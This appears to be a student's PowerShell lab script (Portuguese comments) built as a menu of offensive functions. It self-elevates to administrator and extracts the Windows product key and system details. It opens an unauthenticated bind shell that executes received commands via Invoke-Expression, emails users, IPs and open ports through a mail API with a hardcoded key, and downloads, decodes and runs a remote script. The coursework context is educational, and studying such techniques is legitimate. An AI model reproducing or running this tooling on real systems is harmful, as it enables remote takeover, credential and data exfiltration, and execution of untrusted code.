<#
Autor: Rodrigo Branco (26716)
Data/Hora: 12-02-2026 10:30
Objetivo geral: Laboratorio TIL EN em PowerShell
Objetivo detalhado: Cumprir requisitos solicitados pelo docente
Nota: Script educativo escrito de forma simples
#>

$global:caminhoScript = Split-Path -Parent $PSCommandPath
if ([string]::IsNullOrWhiteSpace($global:caminhoScript)) {
	$global:caminhoScript = (Get-Location).Path
}

$global:arquivoLog = Join-Path $global:caminhoScript "[26716-Rodrigo]-TIL-EN.log"
$global:arquivoHtml = Join-Path $global:caminhoScript "[26716-Rodrigo]-TIL-EN.html"
$global:arquivoHash = Join-Path $global:caminhoScript "[26716-Rodrigo]-TIL-EN.hash"
$global:arquivoPdf = Join-Path $global:caminhoScript "[26716-Rodrigo]-TIL-EN.pdf"
$global:arquivosCriados = @()
$global:eventosHtml = @()
$global:trabalhoBind = $null
$global:portoBindAtual = $null
$global:resumoSistema = $null
$global:logEncerrado = $false

function ConfigurarCodificacao {
	<# Ajusta a consola para UTF-8 para mostrar acentos corretamente #>
	try {
		$executable = Join-Path $env:SystemRoot "System32\chcp.com"
		if (Test-Path -LiteralPath $executable) {
			& $executable 65001 > $null 2>&1
		}
	}
	catch {}

	try {
		$script:OutputEncoding = [System.Text.Encoding]::UTF8
		[Console]::InputEncoding = [System.Text.Encoding]::UTF8
		[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
	}
	catch {}
}

function AdicionarArquivo {
	<# Guarda os caminhos dos arquivos gerados para controle posterior #>
	param(
		[string]$Caminho
	)
	if ([string]::IsNullOrWhiteSpace($Caminho)) {
		return
	}
	if (-not ($global:arquivosCriados -contains $Caminho)) {
		$global:arquivosCriados += $Caminho
	}
}

function GarantirArquivoLog {
	<# Cria o arquivo de log e a pasta caso ainda nao existam #>
	try {
		$pastaLog = Split-Path -Parent $global:arquivoLog
		$nomeLog = Split-Path -Leaf $global:arquivoLog
		if (-not [string]::IsNullOrWhiteSpace($pastaLog) -and -not (Test-Path -LiteralPath $pastaLog)) {
			New-Item -Path $pastaLog -ItemType Directory -Force | Out-Null
		}

		if (-not (Test-Path -LiteralPath $global:arquivoLog)) {
			New-Item -Path $pastaLog -Name $nomeLog -ItemType File -Force | Out-Null
		}

		AdicionarArquivo -Caminho $global:arquivoLog
		return $true
	}
	catch {
		Write-Host "Nao foi possivel preparar o arquivo de log: $($_.Exception.Message)" -ForegroundColor Yellow
		return $false
	}
}

function logging {
	<# Registra mensagens vindas das funcoes no arquivo e em memoria #>
	param(
		[Parameter(Mandatory = $true)][string]$NomeFuncao,
		[Parameter(Mandatory = $true)][string]$Mensagem
	)

	$momento = Get-Date -Format "dd-MM-yyyy HH:mm.ss"
	$linha = "$momento | $NomeFuncao | $Mensagem"

	if (-not (GarantirArquivoLog)) {
		return
	}

	try {
		Add-Content -LiteralPath $global:arquivoLog -Value $linha
	}
	catch {
		Write-Host "Nao foi possivel gravar no arquivo de log." -ForegroundColor Yellow
		return
	}
	$global:eventosHtml += [PSCustomObject]@{
		Momento  = $momento
		Origem   = $NomeFuncao
		Mensagem = $Mensagem
	}
}

function ObterIPs {
	<# Recolhe IPs privados e o IP publico para reutilizacao #>
	$privados = Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue | Where-Object {
		$_.IPAddress -ne "127.0.0.1" -and $_.IPAddress -notlike "169.254*"
	} | Select-Object -ExpandProperty IPAddress -Unique

	$ipPublico = "Indisponivel"
	try {
		$resultado = Invoke-RestMethod -Uri "https://api.ipify.org?format=json" -Method Get -TimeoutSec 10
		if ($resultado -and $resultado.ip) {
			$ipPublico = $resultado.ip
		}
	}
	catch {
		$ipPublico = "Erro ao obter IP publico"
	}

	return [PSCustomObject]@{
		Privado = ($privados -join ", ")
		Publico = $ipPublico
	}
}

function ObterChaveWindows {
	<# Tenta obter a chave de produto do Windows de forma simples #>
	try {
		$registo = Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion" -Name DigitalProductId -ErrorAction Stop
		$bytes = $registo.DigitalProductId[52..66]
		$tabela = "BCDFGHJKMPQRTVWXY2346789"
		$chave = ""
		for ($i = 24; $i -ge 0; $i--) {
			$valor = 0
			for ($j = 14; $j -ge 0; $j--) {
				$valor = ($valor * 256) -bxor $bytes[$j]
				$bytes[$j] = [math]::Floor($valor / 24)
				$valor = $valor % 24
			}
			$chave = $tabela[$valor] + $chave
			if (($i % 5) -eq 0 -and $i -ne 0) {
				$chave = "-" + $chave
			}
		}
		return $chave
	}
	catch {
		return "Chave nao disponivel"
	}
}

function ConverterDataDmtf {
	<# Converte valores DMTF em datas legiveis, devolvendo texto quando indisponivel #>
	param(
		[string]$Valor
	)

	if ([string]::IsNullOrWhiteSpace($Valor)) {
		return "Indisponivel"
	}

	try {
		return [Management.ManagementDateTimeConverter]::ToDateTime($Valor)
	}
	catch {
		return "Indisponivel"
	}
}

function ObterResumoSistema {
	<# Junta num objeto as informacoes de hardware, SO e rede #>
	$cs = Get-CimInstance -ClassName Win32_ComputerSystem
	$os = Get-CimInstance -ClassName Win32_OperatingSystem
	$proc = Get-CimInstance -ClassName Win32_Processor | Select-Object -First 1
	$bios = Get-CimInstance -ClassName Win32_BIOS | Select-Object -First 1
	$ips = ObterIPs
	$instalacao = ConverterDataDmtf -Valor $os.InstallDate
	$ultimoArranque = ConverterDataDmtf -Valor $os.LastBootUpTime

	$resumo = [PSCustomObject]@{
		NomeDispositivo          = $cs.Name
		ModeloDispositivo        = $cs.Model
		NomeDominio              = $cs.Domain
		NomeProcessador          = $proc.Name
		NumeroProcessadores      = $cs.NumberOfProcessors
		NumeroNucleos            = $proc.NumberOfCores
		NumeroLogicos            = $proc.NumberOfLogicalProcessors
		MemoriaFisicaTotal       = "{0:N2} GB" -f ($cs.TotalPhysicalMemory / 1GB)
		FabricanteComputador     = $cs.Manufacturer
		SistemaOperativo         = $os.Caption
		Compilacao               = $os.BuildNumber
		Arquitetura              = $os.OSArchitecture
		DataInstalacao           = $instalacao
		UltimaDataExecucao       = $ultimoArranque
		ChaveProduto             = ObterChaveWindows
		NumeroSerie              = $bios.SerialNumber
		IPPrivado                = $ips.Privado
		IPPublico                = $ips.Publico
	}

	$global:resumoSistema = $resumo
	return $resumo
}

function privAdmin {
	<# Garante que o script esta sendo executado com privilegios de administrador #>
	$identidade = [Security.Principal.WindowsIdentity]::GetCurrent()
	$principal = New-Object Security.Principal.WindowsPrincipal($identidade)

	if ($principal.IsInRole([Security.Principal.WindowsBuiltinRole]::Administrator)) {
		Write-Host "~~Executado com privilegios corretos~~" -ForegroundColor Blue
		logging -NomeFuncao "privAdmin" -Mensagem "Privilegios confirmados."
	}
	else {
		Write-Host "~~Vai reiniciar em modo Admin~~" -ForegroundColor Green
		logging -NomeFuncao "privAdmin" -Mensagem "Script sera relancado como administrador."
		Start-Sleep -Seconds 5
		$argumentos = "-NoExit -ExecutionPolicy Bypass -File `"$PSCommandPath`""
		Start-Process -FilePath "powershell.exe" -ArgumentList $argumentos -Verb RunAs
		Exit
	}
}

function infoDeviceSO {
	<# Mostra ao usuario as informacoes recolhidas sobre o dispositivo e SO #>
	$resumo = $global:resumoSistema
	if (-not $resumo) {
		$resumo = ObterResumoSistema
	}
	foreach ($item in $resumo.PSObject.Properties) {
		Write-Host "$($item.Name): $($item.Value)"
	}
	logging -NomeFuncao "infoDeviceSO" -Mensagem "Informacoes apresentadas ao utilizador."
}

function ObterPortosAbertos {
	<# Lista simples dos portos TCP em escuta #>
	try {
		return Get-NetTCPConnection -State Listen -ErrorAction Stop | Select-Object -ExpandProperty LocalPort -Unique | Sort-Object
	}
	catch {
		return @()
	}
}

function PortoEmUso {
	<# Diz se um porto especifico esta ocupado #>
	param(
		[int]$Porto
	)
	return (ObterPortosAbertos | Where-Object { $_ -eq $Porto }).Count -gt 0
}

function bindShell {
	<# Ativa uma bind shell simples validando os portos antes e depois #>
	$portosAntes = ObterPortosAbertos
	Write-Host "Portos antes: $($portosAntes -join ', ')"
	logging -NomeFuncao "bindShell" -Mensagem "Portos antes: $($portosAntes -join ', ')"

	$portoEscolhido = 4444
	while (PortoEmUso -Porto $portoEscolhido) {
		$portoEscolhido++
	}

	if ($global:trabalhoBind -and $global:trabalhoBind.State -eq "Running") {
		Stop-Job -Job $global:trabalhoBind -ErrorAction SilentlyContinue
		Wait-Job -Job $global:trabalhoBind -Timeout 5 | Out-Null
	}

	if ($global:trabalhoBind) {
		Remove-Job -Job $global:trabalhoBind -ErrorAction SilentlyContinue
	}

	$codigo = {
		param($porta)
		$listener = [System.Net.Sockets.TcpListener]::new([System.Net.IPAddress]::Any, $porta)
		$listener.Start()
		while ($true) {
			$cliente = $listener.AcceptTcpClient()
			$stream = $cliente.GetStream()
			$leitor = New-Object System.IO.StreamReader($stream)
			$escritor = New-Object System.IO.StreamWriter($stream)
			$escritor.AutoFlush = $true
			$escritor.WriteLine("Ligacao feita. Digite sair para terminar.")
			while (($linha = $leitor.ReadLine()) -ne $null) {
				if ($linha -eq "sair") {
					break
				}
				try {
					$resultado = Invoke-Expression $linha | Out-String
				}
				catch {
					$resultado = $_.Exception.Message
				}
				$escritor.WriteLine($resultado)
			}
			$cliente.Close()
		}
	}

	$global:trabalhoBind = Start-Job -ScriptBlock $codigo -ArgumentList $portoEscolhido
	$global:portoBindAtual = $portoEscolhido
	Start-Sleep -Seconds 2

	$portosDepois = ObterPortosAbertos
	Write-Host "Portos depois: $($portosDepois -join ', ')"
	logging -NomeFuncao "bindShell" -Mensagem "Portos depois: $($portosDepois -join ', ')"

	if (PortoEmUso -Porto $portoEscolhido) {
		Write-Host "Bind shell ativa no porto $portoEscolhido."
		logging -NomeFuncao "bindShell" -Mensagem "Bind shell ativa no porto $portoEscolhido."
	}
	else {
		Write-Host "Nao foi possivel confirmar a bind shell."
		logging -NomeFuncao "bindShell" -Mensagem "Falha ao ativar a bind shell."
	}
}

function sendInfo {
	<# Envia informacoes do sistema atraves da API fornecida #>
	$resumo = $global:resumoSistema
	if (-not $resumo) {
		$resumo = ObterResumoSistema
	}
	$portos = ObterPortosAbertos -join ", "
	$utilizadores = Get-LocalUser | Select-Object -ExpandProperty Name

	$apiKey = "cb4bce2ddb3c0dadd64d4bdddd675a3a"
	$headers = @{
		"Authorization" = "Bearer $apiKey"
		"Content-Type"  = "application/json"
	}

	$texto = "IP privado: {0}`nIP publico: {1}`nUtilizadores: {2}`nPortos abertos: {3}" -f $resumo.IPPrivado, $resumo.IPPublico, ($utilizadores -join ", "), $portos

	$body = @{
		from    = @{ email = "26716-from@aluno.com"; name = "So coisas boas para nos! 26716" }
		to      = @( @{ email = "mario.candeias@ipbeja.pt" } )
		subject = "Nome da Maquina: $($resumo.NomeDispositivo)"
		text    = $texto
	} | ConvertTo-Json -Depth 4

	try {
		Invoke-RestMethod -Uri "https://sandbox.api.mailtrap.io/api/send/4379877" -Method Post -Headers $headers -Body $body
		Write-Host "Informacoes enviadas com sucesso."
		logging -NomeFuncao "sendInfo" -Mensagem "Informacoes enviadas via email."
	}
	catch {
		Write-Host "Falha ao enviar as informacoes: $($_.Exception.Message)"
		logging -NomeFuncao "sendInfo" -Mensagem "Erro ao enviar via email."
	}
}


function fileDownload {
	<# Transfere o arquivo indicado, executa e mostra dados relacionados #>
	$url = "https://ipbejapt-my.sharepoint.com/:u:/g/personal/mario_candeias_ipbeja_pt/IQDNKOqNTb6YQq4xudCiLOTXAWIs1E6T28K-bJGmeFg8z_8"
	$destino = Join-Path $global:caminhoScript "script_remoto.ps1"
	try {
		Invoke-WebRequest -Uri $url -OutFile $destino -UseBasicParsing
		Write-Host "Arquivo transferido para $destino"
		logging -NomeFuncao "fileDownload" -Mensagem "Arquivo transferido para $destino."
		AdicionarArquivo -Caminho $destino
	}
	catch {
		Write-Host "Nao foi possivel transferir o arquivo: $($_.Exception.Message)"
		logging -NomeFuncao "fileDownload" -Mensagem "Falha na transferencia."
		return
	}

	$conteudoTransferido = $null
	try {
		$conteudoTransferido = Get-Content -LiteralPath $destino -Raw
	}
	catch {}

	if (-not [string]::IsNullOrWhiteSpace($conteudoTransferido) -and $conteudoTransferido -match "(?is)<html.*?Object moved.*?<a\s+href=[""']([^""']+)[""']") {
		$linkRedirecionado = $matches[1]
		$linkRedirecionado = [System.Net.WebUtility]::HtmlDecode($linkRedirecionado)
		if (-not [string]::IsNullOrWhiteSpace($linkRedirecionado)) {
			if ($linkRedirecionado -notmatch "download=1") {
				if ($linkRedirecionado -like "*?*") {
					$separador = "&"
				}
				else {
					$separador = "?"
				}
				$linkRedirecionado = "{0}{1}download=1" -f $linkRedirecionado, $separador
			}

			try {
				Invoke-WebRequest -Uri $linkRedirecionado -OutFile $destino -UseBasicParsing
				Write-Host "Redirecionamento SharePoint seguido automaticamente."
				logging -NomeFuncao "fileDownload" -Mensagem "Redirecionamento seguido para $linkRedirecionado."
				$conteudoTransferido = Get-Content -LiteralPath $destino -Raw
			}
			catch {
				Write-Host "Falha ao seguir redirecionamento: $($_.Exception.Message)"
				logging -NomeFuncao "fileDownload" -Mensagem "Falha ao seguir redirecionamento SharePoint."
				return
			}
		}
	}

	if (-not [string]::IsNullOrWhiteSpace($conteudoTransferido)) {
		try {
			$padraoDownload = [regex]'"\.downloadUrl(?:NoAuth)?"\s*:\s*"([^"\\]*(?:\\.[^"\\]*)*)"'
			$encontro = $padraoDownload.Match($conteudoTransferido)
			if ($encontro.Success) {
				$urlCodificada = $encontro.Groups[1].Value
				$urlFinal = [System.Text.RegularExpressions.Regex]::Unescape($urlCodificada)
				if (-not [string]::IsNullOrWhiteSpace($urlFinal)) {
					try {
						Invoke-WebRequest -Uri $urlFinal -OutFile $destino -UseBasicParsing
						Write-Host "URL de download real obtida a partir da pagina."
						logging -NomeFuncao "fileDownload" -Mensagem "Download final obtido de JSON interno."
						$conteudoTransferido = Get-Content -LiteralPath $destino -Raw
					}
					catch {
						Write-Host "Falha ao descarregar a partir da URL real: $($_.Exception.Message)"
						logging -NomeFuncao "fileDownload" -Mensagem "Falha ao usar URL interno de download."
						return
					}
				}
			}
		}
		catch {}
	}

	if (-not [string]::IsNullOrWhiteSpace($conteudoTransferido)) {
		$textoTrim = $conteudoTransferido.Trim()
		if ($textoTrim -match '^[A-Za-z0-9+/=]+$' -and (($textoTrim.Length % 4) -eq 0)) {
			try {
				$bytes = [Convert]::FromBase64String($textoTrim)
				$encodingFinal = [System.Text.Encoding]::UTF8
				if ($bytes.Length -ge 2) {
					if ($bytes[0] -eq 0xFF -and $bytes[1] -eq 0xFE) {
						$encodingFinal = [System.Text.Encoding]::Unicode
					}
					elseif ($bytes[0] -eq 0xFE -and $bytes[1] -eq 0xFF) {
						$encodingFinal = [System.Text.Encoding]::BigEndianUnicode
					}
				}
				$textoDecodificado = $encodingFinal.GetString($bytes)
				if ($textoDecodificado.StartsWith([char]0xFEFF)) {
					$textoDecodificado = $textoDecodificado.TrimStart([char]0xFEFF)
				}
				if ($textoDecodificado.Contains("`0")) {
					$textoDecodificado = $textoDecodificado -replace "`0", ""
				}
				Set-Content -LiteralPath $destino -Value $textoDecodificado -Encoding UTF8
				Write-Host "Arquivo remoto decodificado de Base64."
				logging -NomeFuncao "fileDownload" -Mensagem "Conteudo remoto decodificado de Base64."
				$conteudoTransferido = $textoDecodificado
			}
			catch {}
		}
	}

	try {
		& $destino
		logging -NomeFuncao "fileDownload" -Mensagem "Arquivo remoto executado."
	}
	catch {
		Write-Host "Erro ao executar o arquivo remoto: $($_.Exception.Message)"
		logging -NomeFuncao "fileDownload" -Mensagem "Erro na execucao do arquivo remoto."
	}

	$info = Get-Item -LiteralPath $destino
	Write-Host "Nome: $($info.Name)"
	Write-Host "Tamanho: $([math]::Round($info.Length / 1KB, 2)) KB"
	Write-Host "Criado em: $($info.CreationTime)"
	Write-Host "Modificado em: $($info.LastWriteTime)"

	$hash = Get-FileHash -LiteralPath $destino -Algorithm SHA512
	Write-Host "Hash SHA512: $($hash.Hash)"
	logging -NomeFuncao "fileDownload" -Mensagem "Hash do arquivo: $($hash.Hash)"

	$utilizadorAtual = Get-LocalUser -Name $env:USERNAME
	$identidade = [Security.Principal.WindowsIdentity]::GetCurrent()
	Write-Host "Utilizador: $($utilizadorAtual.Name)"
	Write-Host "SID: $($identidade.User.Value)"
	Write-Host "Ativo: $($utilizadorAtual.Enabled)"
	Write-Host "Ultimo logon: $($utilizadorAtual.LastLogon)"

	$historico = Get-History | Select-Object -Last 5
	Write-Host "Historico recente de comandos:"
	foreach ($entrada in $historico) {
		Write-Host "ID $($entrada.Id) - $($entrada.CommandLine)"
	}
	logging -NomeFuncao "fileDownload" -Mensagem "Dados do utilizador apresentados."
}

function reportHtml {
	<# Cria um relatorio HTML com todas as mensagens guardadas #>
	if (-not $global:eventosHtml -or $global:eventosHtml.Count -eq 0) {
		Write-Host "Ainda nao existem dados para o relatorio."
		return
	}

	$estilo = @"
<style>
table { border-collapse: collapse; width: 100%; }
th, td { border: 1px solid orange; padding: 6px; }
th { background-color: blue; color: white; }
tr { border-bottom: 1px solid orange; }
</style>
"@

	$linhas = foreach ($evento in $global:eventosHtml) {
		"<tr><td>$($evento.Momento)</td><td>$($evento.Origem)</td><td>$($evento.Mensagem)</td></tr>"
	}

	$conteudo = @()
	$conteudo += "<html>"
	$conteudo += "<head><meta charset='utf-8'><title>Relatorio TIL EN</title>$estilo</head>"
	$conteudo += "<body>"
	$conteudo += "<h1>Relatorio das acoes do script</h1>"
	$conteudo += "<table><thead><tr><th>Momento</th><th>Origem</th><th>Mensagem</th></tr></thead><tbody>"
	$conteudo += $linhas
	$conteudo += "</tbody></table>"
	$conteudo += "bobi9"
	$conteudo += "</body>"
	$conteudo += "</html>"

	Set-Content -LiteralPath $global:arquivoHtml -Value $conteudo -Encoding UTF8
	AdicionarArquivo -Caminho $global:arquivoHtml
	Write-Host "Relatorio HTML criado em $($global:arquivoHtml)"
	logging -NomeFuncao "reportHtml" -Mensagem "Relatorio HTML criado."
}

function FecharLog {
	<# Acrescenta as linhas finais exigidas no arquivo de log #>
	if ($global:logEncerrado) {
		return
	}

	if (-not (GarantirArquivoLog)) {
		return
	}

	if (Test-Path -LiteralPath $global:arquivoLog) {
		Add-Content -LiteralPath $global:arquivoLog -Value "bobi4"
		Add-Content -LiteralPath $global:arquivoLog -Value ("Fim do log: {0}" -f (Get-Date -Format "dd-MM-yyyy HH:mm.ss"))
	}
	$global:logEncerrado = $true
}

function ExitScript {
	<# Processa o fecho do script, hashes e limpeza #>
	logging -NomeFuncao "ExitScript" -Mensagem "Rotina de saida iniciada."

	if ($global:trabalhoBind -and $global:trabalhoBind.State -eq "Running") {
		Stop-Job -Job $global:trabalhoBind -ErrorAction SilentlyContinue
		Wait-Job -Job $global:trabalhoBind -Timeout 5 | Out-Null
	}

	if ($global:trabalhoBind) {
		Remove-Job -Job $global:trabalhoBind -ErrorAction SilentlyContinue
	}

	$arquivosParaHash = @($global:arquivoLog, $global:arquivoHtml, $PSCommandPath, $global:arquivoPdf)
	$linhasHash = @()
	foreach ($arquivo in $arquivosParaHash) {
		if (Test-Path -LiteralPath $arquivo) {
			AdicionarArquivo -Caminho $arquivo
			$hash = Get-FileHash -Algorithm SHA512 -LiteralPath $arquivo
			$linhasHash += "{0} | {1}" -f $hash.Path, $hash.Hash
		}
	}

	if ($linhasHash.Count -gt 0) {
		Set-Content -LiteralPath $global:arquivoHash -Value $linhasHash -Encoding UTF8
		AdicionarArquivo -Caminho $global:arquivoHash
	}

	$momentoFim = Get-Date -Format "dd-MM-yyyy HH:mm.ss"
	logging -NomeFuncao "ExitScript" -Mensagem "Script terminado em $momentoFim."
	FecharLog
	Write-Host "Script terminado em $momentoFim"
	Write-Host "Confirme os arquivos: [26716-Rodrigo]-TIL-EN.ps1/.pdf/.log/.html/.hash"
	Exit
}

function MostrarMenu {
	<# Mostra o menu principal ao utilizador #>
	Write-Host "================ MENU ================"
	Write-Host "1 - Ver informacoes do dispositivo"
	Write-Host "2 - Ativar bind shell"
	Write-Host "3 - Enviar informacoes por email"
	Write-Host "4 - Transferir arquivo remoto"
	Write-Host "5 - Criar relatorio HTML"
	Write-Host "6 - Exit"
	Write-Host "======================================"
}

function Main {
	<# Controla o fluxo principal com menu em loop #>
	$momentoInicio = Get-Date -Format "dd-MM-yyyy HH:mm.ss"
	Write-Host "Script iniciado em $momentoInicio"
	logging -NomeFuncao "Main" -Mensagem "Script iniciado em $momentoInicio."

	do {
		MostrarMenu
		$opcao = Read-Host "Selecione uma opcao"
		logging -NomeFuncao "Main" -Mensagem "Opcao escolhida: $opcao"

		switch ($opcao) {
			"1" { infoDeviceSO }
			"2" { bindShell }
			"3" { sendInfo }
			"4" { fileDownload }
			"5" { reportHtml }
			"6" { ExitScript }
			Default {
				Write-Host "Opcao invalida, tente novamente."
				logging -NomeFuncao "Main" -Mensagem "Opcao invalida fornecida."
			}
		}
	} while ($true)
}

ConfigurarCodificacao
GarantirArquivoLog | Out-Null
privAdmin
Main

